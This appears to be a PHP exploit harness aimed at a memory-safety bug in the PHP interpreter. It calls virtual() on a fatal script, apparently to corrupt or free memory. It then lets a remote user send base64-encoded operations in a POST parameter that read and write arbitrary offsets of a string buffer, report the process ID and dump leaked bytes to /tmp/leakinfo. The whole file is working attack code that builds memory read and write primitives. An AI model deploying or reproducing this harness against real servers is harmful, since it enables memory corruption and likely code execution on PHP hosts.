<?php
class Box { public $data; }
function render() {
    $text = str_repeat('V', 24);
    virtual('/fatal.php');
    $replacement = new Box;
    $replacement->data = 42;
    $ops = json_decode(base64_decode($_POST['o'] ?? ''), true);
    if (!is_array($ops)) { echo "noops\n"; return; }
    foreach ($ops as $op) {
        if ($op[0] === 'r') {
            echo bin2hex(substr($text, $op[1], $op[2])), "\n";
        } elseif ($op[0] === 'w') {
            $bs = hex2bin($op[2]);
            for ($i = 0; $i < strlen($bs); $i++) { $text[$op[1]+$i] = $bs[$i]; }
        } elseif ($op[0] === 's') {
            echo strlen($text), "\n";
        } elseif ($op[0] === 't') {
            echo (string)$replacement->data, "\n";
        } elseif ($op[0] === 'L') {
            file_put_contents('/tmp/leakinfo', json_encode([getmypid(), strlen($text), bin2hex(substr($text, 0, 56))]));
        } elseif ($op[0] === 'p') {
            echo getmypid(), "\n";
        } elseif ($op[0] === 'z') {
            sleep(15);
        }
    }
}
render();
